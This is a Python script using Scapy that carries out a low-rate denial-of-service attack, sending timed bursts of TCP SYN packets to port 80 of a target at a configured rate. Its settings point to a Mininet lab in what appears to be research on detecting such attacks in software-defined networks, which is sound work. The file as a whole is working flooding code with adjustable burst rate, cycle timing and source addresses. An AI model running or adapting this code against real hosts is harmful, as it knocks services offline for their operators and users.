#mkdir -p ~/Desktop/set3/run_{1..10}
import os
from time import sleep, time
from scapy.all import Ether, IP, TCP, send, sendp
import csv

def get_mac_from_arp(ip):
    """Reads the system ARP cache to resolve the MAC address of an IP address."""
    try:
        with open("/proc/net/arp", "r") as f:
            lines = f.readlines()[1:]  # Skip header line
            for line in lines:
                parts = line.split()
                if len(parts) >= 4 and parts[0] == ip:
                    return parts[3]
    except Exception:
        pass
    return None

def ldos_attack(attacker_ips, attacker_interfaces, target_ip, T, t, R, attack_duration, log_file):
    """
    Simulates an LDOS attack from multiple attackers and logs attack times.

    Args:
        attacker_ips (list): List of source IPs for attackers.
        attacker_interfaces (list): List of interfaces for attackers.
        target_ip (str): Target IP address for the attack.
        T (float): Total time for one cycle (burst + idle) in seconds.
        t (float): Burst duration in seconds.
        R (float): Rate in Mbps during the burst.
        attack_duration (int): Total duration of the attack in seconds.
        log_file (str): Path to the CSV file to log attack times.
    """
    packet_size = 1700  # Packet size in bytes 1700
    burst_rate = (R * 1e6) / (8 * packet_size)  # Packets per second
    packets_per_burst = int(burst_rate * t)     # Total packets in one burst
    sleep_time = T - t                          # Idle time after each burst

    # Resolve target MAC address from local ARP table (Mininet installs static ARP)
    target_mac = get_mac_from_arp(target_ip)
    if target_mac:
        print(f"Resolved target MAC for {target_ip} to: {target_mac}")
    else:
        print(f"Warning: Could not resolve target MAC for {target_ip} from ARP cache. Falling back to L3 sending.")

    # Record the start time
    attack_start_time = time()
    print(f"Attack started at: {attack_start_time:.7f}")

    # Calculate end time
    end_time = attack_start_time + attack_duration

    total_attack_pkts_sent = 0  # Total packets sent across all attackers

    # Attack loop
    while time() < end_time:
        # Iterate through attackers
        for attacker_ip, iface in zip(attacker_ips, attacker_interfaces):
            print(f"[{attacker_ip}] Sending burst to {target_ip} via {iface}")
            for _ in range(packets_per_burst):
                if target_mac:
                    packet = Ether(dst=target_mac) / IP(src=attacker_ip, dst=target_ip) / TCP(dport=80, flags='S')
                    try:
                        sendp(packet, iface=iface, verbose=False)
                        total_attack_pkts_sent += 1
                    except OSError as e:
                        if "Network is unreachable" in str(e):
                            print(f"Source {attacker_ip} is blocked or not available. Skipping.")
                            break
                        else:
                            print(f"Error sending packet (sendp): {e}")
                            sleep(1)
                else:
                    packet = IP(src=attacker_ip, dst=target_ip) / TCP(dport=80, flags='S')
                    try:
                        send(packet, iface=iface, verbose=False)
                        total_attack_pkts_sent += 1
                    except OSError as e:
                        if "Network is unreachable" in str(e):
                            print(f"Source {attacker_ip} is blocked or not available. Skipping.")
                            break
                        else:
                            print(f"Error sending packet (send): {e}")
                            sleep(1)

        # Sleep for idle duration
        sleep(sleep_time)

    # Record the end time
    attack_end_time = time()
    print(f"Attack ended at: {attack_end_time:.7f}")
    print(f"Total attack packets sent: {total_attack_pkts_sent}")

    # Log the attack times to a CSV file
    log_attack_times(log_file, attack_start_time, attack_end_time, total_attack_pkts_sent)
    print(f"Attack times logged in: {log_file}")

def log_attack_times(log_file, start_time, end_time, total_packets):
    """
    Logs the attack start and end times in a CSV file.

    Args:
        log_file (str): Path to the CSV file.
        start_time (float): Start time of the attack (raw time in float).
        end_time (float): End time of the attack (raw time in float).
        total_packets (int): Total number of packets sent.
    """
    # Check if the file exists
    file_exists = os.path.isfile(log_file)

    # Write to the CSV file
    with open(log_file, 'a', newline='') as csvfile:
        writer = csv.writer(csvfile)
        # Write the header if the file is new
        if not file_exists:
            writer.writerow(['Start Time', 'End Time', 'Total Packets Sent'])
        # Write the raw time values with full precision
        writer.writerow([f"{start_time:.7f}", f"{end_time:.7f}", total_packets])


# Parameters for Attacker
attacker_interfaces = ["h1-eth0"]  # List of interfaces
attacker_ips = ["10.0.0.1"]                    # List of source IPs
target_ip = "10.0.0.5"                                    # Target IP (victim h5)
T = 1                                                      # Total cycle time in seconds
t = 0.3                                                   # Burst duration in seconds
R = 75                                                     # Rate during burst in Mbps
attack_duration =5                                    # Duration of the attack in seconds
log_file = "/home/anuj/Desktop/ldos-sdn-detection/results/logs/venky.csv"          # File to store attack start and end times

# Execute the attack
ldos_attack(attacker_ips, attacker_interfaces, target_ip, T, t, R, attack_duration, log_file)
